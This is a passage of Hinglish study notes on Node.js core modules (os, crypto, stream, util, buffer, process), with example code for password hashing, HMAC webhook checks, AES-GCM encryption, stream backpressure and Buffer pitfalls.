Production mein monitoring tools (Kubernetes, load balancers) yeh check karte hain:

const os = require('node:os');
const express = require('express');
const app = express();

app.get('/health', (req, res) => {
  const MB = 1024 ** 2;
  res.json({
    status: 'ok',
    host: os.hostname(),                    // kaunsa server/container jawab de raha hai
    platform: `${os.platform()} ${os.arch()}`,
    cpus: os.availableParallelism(),
    systemMemory: {
      totalMB: Math.round(os.totalmem() / MB),
      freeMB: Math.round(os.freemem() / MB),
    },
    processMemoryMB: Math.round(process.memoryUsage().rss / MB),
    systemUptimeSec: Math.round(os.uptime()),
    appUptimeSec: Math.round(process.uptime()),   // app kitni der se chal rahi hai
  });
});
app.listen(3000);
hostname logs mein bhi daalte hain, taaki pata chale ki kaunse server pe error aaya:

logger.error({ host: os.hostname(), msg: 'Payment failed' });


```

# crypto module
The crypto module is a built-in Node.js module that provides cryptographic functionality such as hashing, encryption, decryption, digital signatures, and random data generation.


```js

crypto Node ka core module hai jo security ke kaam karta hai: hashing, password ko safely store karna, secure random tokens, encryption/decryption, aur digital signatures. Andar se yeh OpenSSL use karta hai.


const crypto = require("crypto");

const hash = crypto
  .createHash("sha256")
  .update("hello")
  .digest("hex");

console.log(hash);
// 2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824

⚠️ Base64 encryption NAHI hai. "aGVsbG8=" koi bhi decode karke "hello" padh sakta hai.

1. Hashing: data ka fingerprint 🔏
crypto.createHash('sha256').update('hello').digest('hex');
// '2cf24dba5fb0a30e26e83b2ac5b9e29e1b161e5c1fa7425e73043362938b9824'
Hash ki properties:

Same input → hamesha same hash
Thoda sa badlo → poora alag hash (hello vs Hello)
One-way: hash se original wapas nahi milta
Fixed size: 1 letter ho ya 1 GB file, SHA-256 hamesha 64 hex characters
crypto.createHash('sha256').update('hello').digest('hex');   // 2cf24d...
crypto.createHash('sha256').update('Hello').digest('hex');   // 185f8d... (bilkul alag!)
Real use: file sahi download hui ya nahi (checksum)

const fs = require('node:fs');
const { pipeline } = require('node:stream/promises');

async function fileHash(file) {
  const hash = crypto.createHash('sha256');
  await pipeline(fs.createReadStream(file), hash);   // badi file bhi, stream se
  return hash.digest('hex');
}
Kaunsa algorithm: sha256 ya sha512 ✅. md5 aur sha1 toot chuke hain ❌, security ke liye kabhi mat use karo (sirf non-security checksums ke liye theek).

2. 🔑 Password hashing: sabse important interview topic
❌ Galat tareeke
db.save({ password: 'vinay123' });                             // ❌ plain text: DB leak = sab passwords leak
db.save({ password: sha256('vinay123') });                     // ❌ fast hash: hackers arbo guesses/sec try karte hain
SHA-256 passwords ke liye kyun galat?

Bahut fast hai: GPU ek second mein arbo hashes bana leta hai, to brute-force aasan
Same password = same hash: do users ka vinay123 ho to dono ka hash same. “Rainbow tables” (pehle se bane hashes ki list) se turant pakda jaata hai
✅ Sahi tareeka: salt + slow hash (scrypt)
Salt = har user ke liye ek random value, jo password ke saath mix hoti hai. Same password, alag hash
Slow hash (scrypt, pbkdf2, bcrypt, argon2): jaan boojh ke dheema, taaki guessing mehengi ho
const crypto = require('node:crypto');
const { promisify } = require('node:util');
const scrypt = promisify(crypto.scrypt);   // async → thread pool, main thread free ✅

// Signup ke waqt
async function hashPassword(password) {
  const salt = crypto.randomBytes(16).toString('hex');   // har user ka naya salt
  const hash = await scrypt(password, salt, 64);         // 64-byte key
  return `${salt}:${hash.toString('hex')}`;               // salt + hash DONO save karo
}

// Login ke waqt
async function verifyPassword(password, stored) {
  const [salt, hashHex] = stored.split(':');
  const hash = await scrypt(password, salt, 64);          // same salt se dobara hash
  return crypto.timingSafeEqual(hash, Buffer.from(hashHex, 'hex'));   // safe compare
}

const stored = await hashPassword('vinay123');
// 'a3f9c1...:7b2e44...'   ← DB mein yeh jaata hai

await verifyPassword('vinay123', stored);   // true ✅
await verifyPassword('wrong', stored);      // false ❌
Salt secret nahi hai. Use hash ke saath hi DB mein rakhte hain. Uska kaam sirf har hash ko unique banana hai.

timingSafeEqual kyun, === kyun nahi? === pehla alag character milte hi ruk jaata hai, to jitne zyada characters match, utna zyada time. Hacker time naap ke thoda thoda guess kar sakta hai (timing attack). timingSafeEqual hamesha same time leta hai.

Real projects mein aksar bcrypt ya argon2 library use hoti hai (npm install bcrypt). Dono same idea pe kaam karte hain, aur salt khud sambhalte hain:

const bcrypt = require('bcrypt');
const hash = await bcrypt.hash('vinay123', 12);    // 12 = cost factor (kitna slow)
await bcrypt.compare('vinay123', hash);            // true
3. 🎲 Secure random values
crypto.randomBytes(32).toString('hex');   // 64-char token: password reset, API keys
crypto.randomUUID();                      // '3b241101-e2bb-4255-8caf-4136c566a962'
crypto.randomInt(100000, 1000000);        // 6-digit OTP: 482913
⚠️ Math.random() security ke liye KABHI nahi:

Math.random().toString(36).slice(2);   // ❌ predictable: pattern guess ho sakta hai
crypto.randomBytes(32).toString('hex'); // ✅ cryptographically secure
Real use: password reset link

const token = crypto.randomBytes(32).toString('hex');
const tokenHash = crypto.createHash('sha256').update(token).digest('hex');
await db.saveResetToken(userId, tokenHash, Date.now() + 15 * 60 * 1000);   // hash save, 15 min expiry
sendEmail(user.email, `https://app.com/reset?token=${token}`);             // asli token email mein
DB leak ho jaaye, tab bhi hacker ke paas sirf hash hoga, kaam ka token nahi.

4. HMAC: “yeh message asli hai aur kisi ne badla nahi” ✍️
HMAC = hash + secret key. Sirf jiske paas key hai, wahi sahi HMAC bana sakta hai.

const secret = process.env.WEBHOOK_SECRET;
crypto.createHmac('sha256', secret).update('message').digest('hex');
Real use: webhook verify karna (Stripe, Razorpay, GitHub sab yahi karte hain):

app.post('/webhook', express.raw({ type: 'application/json' }), (req, res) => {
  const received = Buffer.from(req.get('X-Signature') || '', 'hex');
  const expected = crypto.createHmac('sha256', process.env.WEBHOOK_SECRET)
                         .update(req.body)            // RAW body (parsed JSON nahi)
                         .digest();

  if (received.length !== expected.length || !crypto.timingSafeEqual(received, expected)) {
    return res.status(401).send('Invalid signature');   // ❌ fake request
  }
  const event = JSON.parse(req.body);
  // ✅ asli payment event, ab process karo
  res.sendStatus(200);
});
Isse koi bhi aapke /webhook pe nakli “payment success” nahi bhej sakta.
(JWT tokens, jaise HS256, bhi andar se yahi HMAC use karte hain.)

5. 🔒 Encryption: AES-256-GCM (symmetric, ek hi key)
Jab data wapas padhna bhi hai, jaise user ka phone number ya bank account encrypted store karna:

const crypto = require('node:crypto');
const KEY = crypto.randomBytes(32);   // 256-bit key → real app mein env/secret manager se lo, code mein nahi!

function encrypt(text) {
  const iv = crypto.randomBytes(12);                          // har baar NAYA iv (zaroori)
  const cipher = crypto.createCipheriv('aes-256-gcm', KEY, iv);
  const encrypted = Buffer.concat([cipher.update(text, 'utf8'), cipher.final()]);
  const tag = cipher.getAuthTag();                            // tamper-proof seal
  return Buffer.concat([iv, tag, encrypted]).toString('base64');
}

function decrypt(payload) {
  const buf = Buffer.from(payload, 'base64');
  const iv = buf.subarray(0, 12);
  const tag = buf.subarray(12, 28);
  const data = buf.subarray(28);
  const decipher = crypto.createDecipheriv('aes-256-gcm', KEY, iv);
  decipher.setAuthTag(tag);                                   // data badla hai to final() error dega
  return Buffer.concat([decipher.update(data), decipher.final()]).toString('utf8');
}

const secret = encrypt('Card: 4111-1111-1111-1111');
console.log(secret);           // 'q8Zt3...' (padhne layak nahi)
console.log(decrypt(secret));  // 'Card: 4111-1111-1111-1111' ✅


GCM kyun? Yeh encryption ke saath tampering bhi pakadta hai. Purane aes-256-cbc mein yeh nahi hota.

6. 🔐 Asymmetric: public / private key (signatures)

Do keys: private key (secret, sirf aapke paas) aur public key (sabko de sakte ho).

Sign = private key se. Verify = public key se. Isse saabit hota hai ki "yeh message maine bheja"
const { publicKey, privateKey } = crypto.generateKeyPairSync('ed25519');

const message = Buffer.from('Transfer ₹500 to Raj');
const signature = crypto.sign(null, message, privateKey);            // sirf owner kar sakta hai

crypto.verify(null, message, publicKey, signature);                  // true ✅
crypto.verify(null, Buffer.from('Transfer ₹50000 to Raj'), publicKey, signature);   // false ❌ (badla gaya)

Real use: JWT RS256 / EdDSA (auth server private key se sign karta hai, baaki services public key se verify), HTTPS certificates, software updates.

Web Crypto API (browser jaisa)

Node mein browser wala crypto bhi globally available hai:

crypto.randomUUID();                               // global, require bhi nahi
const data = new TextEncoder().encode('hello');
const hash = await crypto.subtle.digest('SHA-256', data);   // promise-based

Jab code browser aur Node dono mein chalana ho, to yeh useful hai.

```
crypto
├── Hashing
├── Encryption
├── Decryption
├── Random tokens
└── Digital signatures


# stream module
The stream module provides APIs for handling data as a continuous sequence of chunks instead of loading the entire data into memory at once.
Streams
├── Readable
├── Writable
├── Duplex
└── Transform
Large files
Video/audio streaming
HTTP request/response
File uploads/downloads
```js


Stream data ko ek saath nahi, chhote tukdon (chunks) mein padhne, likhne aur process karne ka tareeka hai. Poora data memory mein laaye bina, jaise jaise aata hai, waise waise kaam hota hai.

const { Readable, Writable, Transform, pipeline } = require('node:stream');

const fs = require("fs");

const stream = fs.createReadStream("large-video.mp4");

stream.on("data", (chunk) => {
  console.log("Received chunk:", chunk.length);
});

stream.on("end", () => {
  console.log("Finished");
});

// Instead of:

// 10 GB file
//     ↓
// Load entire file into RAM
//     ↓
// Process

// 10 GB file
//     ↓
// Chunk → Process
// Chunk → Process
// Chunk → Process


. Zarurat kyun? 🎬

YouTube example: aap 2 ghante ki movie dekhte ho. YouTube poori 4 GB movie download hone ka wait nahi karta. Thoda data aaya, chalna shuru. Yahi streaming hai.

Node mein:

// ❌ readFile: poori file pehle RAM mein
const data = await fs.promises.readFile('movie.mp4');   // 4 GB file → 4 GB RAM → 💥 crash ho sakta hai
res.end(data);

// ✅ Stream: 64 KB ke tukdon mein
fs.createReadStream('movie.mp4').pipe(res);             // file kitni bhi badi ho, RAM ~64 KB



. Readable stream: padhna 📖
a) Events se
const fs = require('node:fs');

const stream = fs.createReadStream('big.txt', {
  encoding: 'utf8',
  highWaterMark: 64 * 1024,   // chunk size: 64 KB (default for files)
});

stream.on('data', (chunk) => console.log('Chunk aaya:', chunk.length));
stream.on('end', () => console.log('File khatam ✅'));
stream.on('error', (err) => console.error('Error:', err.message));   // ⚠️ hamesha lagao
b) for await: modern, sabse saaf ✅
for await (const chunk of fs.createReadStream('big.txt', 'utf8')) {
  console.log('Chunk:', chunk.length);
}
c) Line by line (badi log / CSV file)
const readline = require('node:readline');

const rl = readline.createInterface({ input: fs.createReadStream('app.log') });
let errors = 0;
for await (const line of rl) {
  if (line.includes('ERROR')) errors++;
}
console.log('Total errors:', errors);   // 5 GB log file bhi chalegi



4. Writable stream: likhna ✍️
const out = fs.createWriteStream('output.txt');

out.write('Line 1\n');
out.write('Line 2\n');
out.end('Last line\n');                         // end = "bas, aur nahi aayega"

out.on('finish', () => console.log('Sab likh diya ✅'));
out.on('error', (err) => console.error(err));





5. ⚠️ Backpressure: sabse important interview topic 🏆

Problem: agar padhne wala fast hai (disk se 500 MB/s) aur likhne wala slow (network 1 MB/s), to beech mein data jama hota jaayega, aur RAM bhar jaayegi.

Analogy: nal full speed pe khula hai, lekin balti ka chhed chhota hai. Paani bahar girega 🌊.

Node ka solution: write() false return karta hai jab andar ka buffer (highWaterMark) bhar jaaye. Tab ruk jao, aur 'drain' event ka wait karo.


// ❌ Galat: backpressure ignore kiya → memory badhti jaayegi
const out = fs.createWriteStream('huge.txt');
for (let i = 0; i < 1e7; i++) {
  out.write(`Line ${i}\n`);     // return value check hi nahi kiya
}

// ✅ Sahi: write() false de to 'drain' ka wait karo
const { once } = require('node:events');

async function writeMany() {
  const out = fs.createWriteStream('huge.txt');
  for (let i = 0; i < 1e7; i++) {
    const ok = out.write(`Line ${i}\n`);
    if (!ok) await once(out, 'drain');   // buffer khaali hone do, phir aage
  }
  out.end();
}


write() → true  → likhte raho ✅
write() → false → RUKO ✋ ... 'drain' event → phir likho ▶️

Achhi khabar: pipe() aur pipeline() yeh backpressure khud sambhal lete hain. Isliye manual write loop kam hi likhna padta hai.


6. pipe() vs pipeline() 🔗
pipe(): simple, lekin errors mein kamzor
fs.createReadStream('a.txt')
  .pipe(zlib.createGzip())
  .pipe(fs.createWriteStream('a.txt.gz'));

Problem: beech ki kisi stream mein error aaye, to baaki streams band nahi hoti (memory / file handle leak), aur har stream pe alag .on('error') lagana padta hai.


pipeline(): ✅ hamesha yeh use karo
const { pipeline } = require('node:stream/promises');
const zlib = require('node:zlib');

try {
  await pipeline(
    fs.createReadStream('a.txt'),
    zlib.createGzip(),
    fs.createWriteStream('a.txt.gz')
  );
  console.log('Compressed ✅');
} catch (err) {
  console.error('Pipeline failed:', err.message);   // ek hi jagah saare errors
}


Apni custom streams banana 🛠️
Transform: data badalna (sabse useful)
const { Transform } = require('node:stream');

const upperCase = new Transform({
  transform(chunk, encoding, callback) {
    callback(null, chunk.toString().toUpperCase());   // (error, badla hua data)
  },
});

await pipeline(
  fs.createReadStream('input.txt'),
  upperCase,
  fs.createWriteStream('output.txt')
);
Readable: kisi bhi array / generator se
const { Readable } = require('node:stream');

const numbers = Readable.from([1, 2, 3, 4, 5]);
for await (const n of numbers) console.log(n);

// Async generator: jaise DB se page by page data
async function* fetchUsers() {
  for (let page = 1; page <= 3; page++) {
    yield* await db.getUsers({ page, limit: 1000 });
  }
}
Readable.from(fetchUsers());
Writable: kahin bhi bhejna
const { Writable } = require('node:stream');

const saveToDb = new Writable({
  objectMode: true,                                  // chunks = JS objects (Buffer nahi)
  async write(user, encoding, callback) {
    try { await db.insert(user); callback(); }
    catch (err) { callback(err); }
  },
});

objectMode: true = stream mein Buffers/strings ki jagah JavaScript objects bhejo. Data processing pipelines ke liye bahut useful.



Real project examples 🏗️
a) Video streaming server
const http = require('node:http');
const { pipeline } = require('node:stream/promises');

http.createServer(async (req, res) => {
  res.writeHead(200, { 'Content-Type': 'video/mp4' });
  try {
    await pipeline(fs.createReadStream('movie.mp4'), res);   // ✅ memory chhoti, user ko turant shuru
  } catch (err) {
    console.error('Stream error:', err.message);              // jaise user ne tab band kar diya
  }
}).listen(3000);
b) Badi CSV file → transform → database
const csvToObjects = new Transform({
  readableObjectMode: true,
  transform(line, enc, cb) {
    const [name, email] = line.toString().split(',');
    cb(null, { name, email });
  },
});

await pipeline(
  readline-style line stream...,   // 1 crore rows bhi chalegi
  csvToObjects,
  saveToDb
);
(Real projects mein lines todne ke liye csv-parse jaisi library ka stream use karte hain.)

c) Compressed download on the fly
app.get('/export', async (req, res) => {
  res.setHeader('Content-Type', 'application/gzip');
  res.setHeader('Content-Disposition', 'attachment; filename="report.csv.gz"');
  await pipeline(Readable.from(generateCsvRows()), zlib.createGzip(), res);
});
Report file mein save kiye bina, banate banate compress karke user ko bhej di. ✅

d) File upload ko seedha disk pe
app.post('/upload', async (req, res) => {
  await pipeline(req, fs.createWriteStream(path.join(__dirname, 'uploads', 'file.bin')));
  res.send('Uploaded ✅');   // 2 GB upload bhi, RAM mein poora nahi aaya
});




```



# util module 
The util module provides various utility functions for common Node.js tasks, such as formatting, inspection, and converting callback-based functions into Promise-based functions.

```js
util Node ka core module hai jisme chhote chhote helper tools hain: callback functions ko Promise banana, objects ko achhe se print karna, types check karna, deep compare karna, aur deprecation warnings dena. Node khud andar yeh sab use karta hai.

const util = require('node:util');


const util = require("util");

console.log(
  util.format("Hello %s, age %d", "Priti", 25)
);//Hello Priti, age 25



util.promisify(): callback → Promise ⭐ (sabse zyada use)
Purane Node APIs callback wale hain: (err, result) => {}. promisify unhe Promise wala bana deta hai, taaki async/await use kar sako.

const util = require('node:util');
const fs = require('node:fs');

// ❌ Callback style
fs.readFile('a.txt', 'utf8', (err, data) => {
  if (err) return console.error(err);
  console.log(data);
});

// ✅ promisify ke baad
const readFile = util.promisify(fs.readFile);
const data = await readFile('a.txt', 'utf8');
Shart: function ka last argument (err, value) wala error-first callback hona chahiye. Yahi Node ka standard pattern hai.

Andar kya karta hai (interview mein khud likhne ko bol sakte hain 🏆):

function myPromisify(fn) {
  return function (...args) {
    return new Promise((resolve, reject) => {
      fn.call(this, ...args, (err, result) => {   // last argument = callback
        if (err) reject(err);
        else resolve(result);
      });
    });
  };
}

const readFile2 = myPromisify(fs.readFile);
await readFile2('a.txt', 'utf8');   // ✅
Real uses:

const sleep = util.promisify(setTimeout);
await sleep(1000);                              // 1 sec ruko

const scrypt = util.promisify(crypto.scrypt);   // crypto wale topic mein yahi kiya tha
const exec = util.promisify(require('node:child_process').exec);
const { stdout } = await exec('git --version');
Note: naye Node mein aksar promise version pehle se milta hai: fs/promises, timers/promises, stream/promises, dns/promises. Pehle wahi check karo; nahi mile to promisify.

util.callbackify(): ulta (Promise → callback)
async function getUser(id) { return { id, name: 'Vinay' }; }

const getUserCb = util.callbackify(getUser);
getUserCb(1, (err, user) => console.log(user));   // purani callback library ke saath jodne ke liye
2. util.inspect(): object ko poora, achhe se print karo 🔍
console.log nested objects ko 2 levels ke baad chhota kar deta hai:

const data = { a: { b: { c: { d: { e: 'deep' } } } } };

console.log(data);
// { a: { b: { c: [Object] } } }      ← andar ka dikha hi nahi 😩

console.log(util.inspect(data, { depth: null, colors: true }));
// { a: { b: { c: { d: { e: 'deep' } } } } }   ✅ poora


Circular objects bhi safe print hote hain (JSON.stringify yahan crash hota hai):

const a = { name: 'A' };
a.self = a;
JSON.stringify(a);      // ❌ TypeError: Converting circular structure to JSON
util.inspect(a);        // ✅ "<ref *1> { name: 'A', self: [Circular *1] }"
Custom print format (jaise password chhupana):

class User {
  constructor(name, password) { this.name = name; this.password = password; }
  [util.inspect.custom]() {
    return `User(${this.name}, password: ****)`;
  }
}
console.log(new User('Vinay', 'secret123'));   // User(Vinay, password: ****) ✅ logs mein leak nahi
3. util.format(): printf jaisa string banana
util.format('%s ki age %d hai', 'Vinay', 25);   // 'Vinay ki age 25 hai'
util.format('Data: %j', { a: 1 });              // 'Data: {"a":1}'
util.format('Obj: %o', { a: [1, 2] });          // object ki detailed form
util.format('%s', 'a', 'extra');                // 'a extra' (bache arguments end mein)


 util.types: pakka type check ✅
const { types } = require('node:util');

types.isPromise(Promise.resolve());     // true
types.isDate(new Date());               // true
types.isRegExp(/abc/);                  // true
types.isAsyncFunction(async () => {});  // true
types.isGeneratorFunction(function* () {});   // true
types.isMap(new Map());                 // true
types.isProxy(new Proxy({}, {}));       // true
types.isNativeError(new TypeError());   // true
instanceof se better kyun? instanceof doosre “realm” (jaise vm context ya worker) se aaye objects pe galat jawab de sakta hai, kyunki wahan ka Date alag constructor hai. util.types andar ka asli type check karta hai.

(Purane util.isArray, util.isString jaise functions deprecated hain. Array.isArray aur typeof use karo.)

5. util.isDeepStrictEqual(): do objects deep compare
const a = { name: 'Vinay', skills: ['js', 'node'] };
const b = { name: 'Vinay', skills: ['js', 'node'] };

a === b;                          // false (alag address, heap wala concept)
util.isDeepStrictEqual(a, b);     // true ✅ andar ki values same
util.isDeepStrictEqual({ x: 1 }, { x: '1' });   // false (strict: 1 !== '1')
Real use: check karna ki config ya state sach mein badli ya nahi, bina lodash ke.

6. util.deprecate(): “yeh function purana hai” warning
Library likh rahe ho aur kisi function ko hatana hai:

const oldGetUser = util.deprecate(
  function getUser(id) { return newGetUser(id); },
  'getUser() is deprecated. Use fetchUser() instead.',
  'DEP_MYLIB_001'
);

oldGetUser(1);
// (node:1234) [DEP_MYLIB_001] DeprecationWarning: getUser() is deprecated. Use fetchUser() instead.
Warning sirf pehli baar dikhti hai, har call pe nahi.

7. Aur useful tools 🧰
util.parseArgs(): CLI arguments parse karna (bina library)
const { values, positionals } = util.parseArgs({
  args: process.argv.slice(2),
  options: {
    port:    { type: 'string', short: 'p', default: '3000' },
    verbose: { type: 'boolean', short: 'v' },
  },
  allowPositionals: true,
});
node cli.js build -p 8080 -v
// values      → { port: '8080', verbose: true }
// positionals → ['build']
util.styleText(): terminal mein rang (Node 20.12+ / 21.7+)
console.log(util.styleText('green', '✅ Success'));
console.log(util.styleText(['red', 'bold'], '❌ Failed'));
Chhote scripts mein chalk library ki zarurat nahi.

util.debuglog(): sirf zarurat pe debug logs
const debug = util.debuglog('payment');
debug('Order %d processed', 101);   // normally CHUP rehta hai
$env:NODE_DEBUG='payment'; node app.js
→ ab hi print hoga: PAYMENT 1234: Order 101 processed

util.inherits(): ⚠️ legacy
Purane code mein classes se pehle inheritance ke liye use hota tha. Ab class ... extends use karo.

TextEncoder / TextDecoder
Pehle util se aate the, ab global hain:

new TextEncoder().encode('hi');                     // Uint8Array [104, 105]
new TextDecoder().decode(new Uint8Array([104, 105]));   // 'hi'
```




# buffer module (Binary Data)
The Buffer class is used in Node.js to work with raw binary data outside the normal JavaScript string/object representation.

"A Buffer is Node's way of handling raw binary data: a fixed-size sequence of bytes, each 0 to 255. It's a subclass of Uint8Array, its memory is allocated outside the V8 heap, and it's a global. Files read without an encoding, stream chunks, network data and crypto output are all Buffers. We create them with Buffer.from for strings or arrays, and Buffer.alloc for zero-filled space. allocUnsafe is faster but may contain old memory, so I only use it when I overwrite it immediately. toString converts back using an encoding like utf8, hex or base64, which is how we do Basic Auth headers or data URLs. String length and byte length differ for non-ASCII text, so for Content-Length I use Buffer.byteLength. subarray shares memory with the original instead of copying, and when collecting stream chunks I join them with Buffer.concat before decoding, or use setEncoding, because a multi-byte character can be split across chunks."


```js
const buffer = Buffer.from("Hello");

console.log(buffer);//<Buffer 48 65 6c 6c 6f>
console.log(buffer.toString());//Hello



Buffer raw binary data, yaani bytes (0 se 255 tak ke numbers), ko store aur handle karne ka tareeka hai. Files, images, network packets, video aur encrypted data, sab andar se bytes hi hain, aur Node unhe Buffer mein rakhta hai.

const buf = Buffer.from('hello');
console.log(buf);   // <Buffer 68 65 6c 6c 6f>   ← 5 bytes (hex mein)
Buffer global hai, to require ki zarurat nahi. (require('node:buffer') sirf extra cheezon ke liye.)

1. Zarurat kyun? 🤔
JavaScript ka string text ke liye bana hai. Lekin server pe aksar binary data aata hai:

🖼️ Image upload (.png, .jpg)
🎵 Audio / video
📦 ZIP / gzip files
🔐 Crypto ke hashes, keys, encrypted data
🌐 TCP / network packets
In sabko string mein daaloge to data kharab ho jaayega. Buffer bytes ko waise ka waisa rakhta hai.

Aap Buffer pehle se use kar rahe ho:

const data = await fs.promises.readFile('photo.png');   // encoding nahi diya → Buffer
stream.on('data', (chunk) => { /* chunk = Buffer */ });
crypto.randomBytes(16);                                 // Buffer
2. Buffer andar se kaisa dikhta hai 🧱
'hello'  →  h    e    l    l    o
            104  101  108  108  111     ← har character ka byte (decimal)
            68   65   6c   6c   6f      ← wahi hex mein (Node yahi dikhata hai)
Buffer = fixed-size bytes ki line. Banne ke baad size nahi badalta
Har box mein 0 se 255 ka number
Andar se yeh Uint8Array hai (JS typed array). Buffer uska Node wala, zyada features wala version hai
Memory V8 heap ke bahar hoti hai (process.memoryUsage().arrayBuffers mein dikhti hai)
Buffer.from('hi') instanceof Uint8Array;   // true
3. Buffer banana 🛠️
// String se
Buffer.from('hello');                 // <Buffer 68 65 6c 6c 6f>
Buffer.from('68656c6c6f', 'hex');     // hex string se → 'hello'
Buffer.from('aGVsbG8=', 'base64');    // base64 se → 'hello'

// Bytes ke array se
Buffer.from([72, 105]);               // <Buffer 48 69> → 'Hi'

// Khaali buffer, fixed size
Buffer.alloc(10);                     // <Buffer 00 00 00 00 00 00 00 00 00 00>  ✅ zeros se bhara
Buffer.alloc(5, 'a');                 // <Buffer 61 61 61 61 61>

// ⚠️ Fast, lekin purana kachra ho sakta hai
Buffer.allocUnsafe(10);               // memory saaf NAHI ki → purana data dikh sakta hai
⚠️ Security trap (interview 🏆): allocUnsafe fast hai kyunki memory saaf nahi karta. Usme pehle ka data (jaise kisi aur user ka password ya token) pada ho sakta hai. Use tabhi karo jab turant poora overwrite karne wale ho. Doubt ho to Buffer.alloc.

(new Buffer() deprecated hai, kabhi mat likho.)

4. Encodings: Buffer ↔ string 🔄
const buf = Buffer.from('Hello vipin');

buf.toString();              // 'Hello vipin'   (default utf8)
buf.toString('hex');         // '48656c6c6f2056696e6179'
buf.toString('base64');      // 'SGVsbG8gVmluYXk='
buf.toString('base64url');   // URL-safe base64 (no + / =)



Real use 1: Basic Auth header

const token = Buffer.from('vinay:secret123').toString('base64');
fetch(url, { headers: { Authorization: `Basic ${token}` } });   // 'Basic dmluYXk6c2VjcmV0MTIz'

Real use 2: image ko data URL banana

const img = await fs.promises.readFile('logo.png');
const dataUrl = `data:image/png;base64,${img.toString('base64')}`;   // <img src="..."> mein seedha

⚠️ Yaad rakho: base64 encryption nahi hai. Koi bhi decode kar sakta hai.

5. ⚠️ Bytes vs characters: length ka trap 🏆
'hello'.length;                    // 5 characters
Buffer.byteLength('hello');        // 5 bytes      ✅ same

'नमस्ते'.length;                   // 6 (UTF-16 code units)
Buffer.byteLength('नमस्ते');        // 18 bytes     😮 har Hindi character 3 bytes

'😀'.length;                       // 2
Buffer.byteLength('😀');           // 4 bytes

Kyun matter karta hai:

HTTP Content-Length header bytes mein hota hai, characters mein nahi:
const body = JSON.stringify({ msg: 'नमस्ते' });
res.setHeader('Content-Length', Buffer.byteLength(body));   // ✅  body.length ❌ galat
DB column ki byte limit (jaise 255 bytes) check karni ho
6. Bytes padhna, likhna, badalna ✏️
const buf = Buffer.from('hello');

buf[0];                 // 104 ('h')
buf[0] = 72;            // 'H' kar diya
buf.toString();         // 'Hello'

buf.length;             // 5 (bytes)
buf.includes('ell');    // true
buf.indexOf('l');       // 2

// Binary protocol / file headers ke numbers
const b = Buffer.alloc(4);
b.writeUInt32BE(305419896);   // big-endian 4-byte number
b;                            // <Buffer 12 34 56 78>
b.readUInt32BE(0);            // 305419896

Real use: file ka asli type check karna (extension pe bharosa mat karo):

const header = (await fs.promises.readFile('upload.bin')).subarray(0, 4);
const isPng = header.equals(Buffer.from([0x89, 0x50, 0x4e, 0x47]));   // PNG "magic bytes"

User ne virus.exe ko photo.png naam de diya ho, to bhi pakda jaayega. 🔐

7. ⚠️ subarray memory SHARE karta hai (trap 🏆)
const original = Buffer.from('hello');
const part = original.subarray(0, 2);   // 'he'

part[0] = 74;                           // 'J'
console.log(original.toString());       // 'Jello' 😱 ORIGINAL bhi badal gaya!

subarray (aur purana slice) copy nahi banata. Wahi memory ka ek hissa dikhata hai. JS arrays ka slice copy banata hai, lekin Buffer ka nahi.

Alag copy chahiye:

const copy = Buffer.from(original.subarray(0, 2));   // ✅ nayi memory

Fayda: badi file ke hisse bina copy kiye padhna = fast + kam memory.

8. Jodna, compare, copy
// Jodna (stream ke chunks ikattha karna)
const chunks = [];
for await (const chunk of req) chunks.push(chunk);
const body = Buffer.concat(chunks);          // ✅ saare tukde ek Buffer mein
const json = JSON.parse(body.toString());

// Compare
Buffer.from('abc').equals(Buffer.from('abc'));    // true
Buffer.compare(a, b);                              // -1 / 0 / 1 (sorting ke liye)
// Secrets compare → crypto.timingSafeEqual(a, b)  (crypto topic yaad hai?)

// Copy
const target = Buffer.alloc(10);
Buffer.from('hi').copy(target, 0);

⚠️ Chunks ko string mein jodne ka trap:

let body = '';
req.on('data', (chunk) => { body += chunk; });   // ❌ Hindi/emoji toot sakte hain

Ek Hindi character ke 3 bytes do alag chunks mein aa sakte hain. body += chunk har chunk ko alag string banata hai, aur aadha character kachra (�) ban jaata hai.
Fix:

// ✅ Option 1: pehle saare Buffers jodo, phir ek baar string banao
const body = Buffer.concat(chunks).toString('utf8');

// ✅ Option 2: stream ko pehle se encoding batao (andar StringDecoder sambhalta hai)
req.setEncoding('utf8');
9. JSON mein Buffer
JSON.stringify(Buffer.from('hi'));
// '{"type":"Buffer","data":[104,105]}'

// Wapas
const parsed = JSON.parse('{"type":"Buffer","data":[104,105]}');
Buffer.from(parsed.data).toString();   // 'hi'

APIs mein binary bhejni ho to aksar base64 string better hoti hai, kyunki chhoti aur saaf hoti hai.
```
```js
process ek global object hai jo abhi chal rahe Node.js program (process) ko represent karta hai. Isse aap program ki jaankari le sakte ho (kaunsa version, kitni memory, kya arguments), environment variables padh sakte ho, input/output kar sakte ho, aur program ko control kar sakte ho (band karna, signals sunna).

console.log(process.pid);   // require ki zarurat nahi, global hai

process khud ek EventEmitter bhi hai, isliye process.on(...) chalta hai.

process
├── 📋 Program ki info      pid, version, platform, argv, cwd() ...
├── 🔐 env                  environment variables
├── 🖥️ stdin/stdout/stderr  input / output streams
├── 📊 Resources            memoryUsage(), cpuUsage(), uptime(), hrtime
├── ⏹️ Control              exit(), exitCode, kill()
├── ⚡ nextTick()            microtask queue
└── 🔔 Events               exit, SIGINT, uncaughtException, unhandledRejection ...
1. 📋 Program ki jaankari
process.pid;            // 12345: is process ka ID (Task Manager mein dikhta hai)
process.ppid;           // parent process ka ID (jisne isko chalaya: terminal/PM2)
process.platform;       // 'win32' | 'linux' | 'darwin'   (os.platform() jaisa)
process.arch;           // 'x64' | 'arm64'
process.version;        // 'v22.14.0'
process.versions;       // { node, v8, uv (libuv), openssl, zlib, ... }  ← andar ki libraries ke versions
process.execPath;       // 'C:\Program Files\nodejs\node.exe'
process.title;          // process ka naam
process.cwd();          // current working directory: jis folder se node chalaya
process.chdir('../');   // cwd badlo (kam hi use hota hai)

⚠️ process.cwd() vs __dirname: yaad hai? cwd() = jahan se chalaya, __dirname = file kahan hai.

// Real use: purane Node version pe app chalne hi mat do
const major = Number(process.versions.node.split('.')[0]);
if (major < 20) {
  console.error('Node 20+ chahiye');
  process.exit(1);
}
2. 🧾 process.argv: command line arguments
node app.js build --port 8080
process.argv;
// [
//   'C:\\Program Files\\nodejs\\node.exe',   ← [0] node ka path
//   'C:\\project\\app.js',                   ← [1] script ka path
//   'build',                                 ← [2] se aapke arguments
//   '--port',
//   '8080'
// ]
const args = process.argv.slice(2);   // ['build', '--port', '8080']

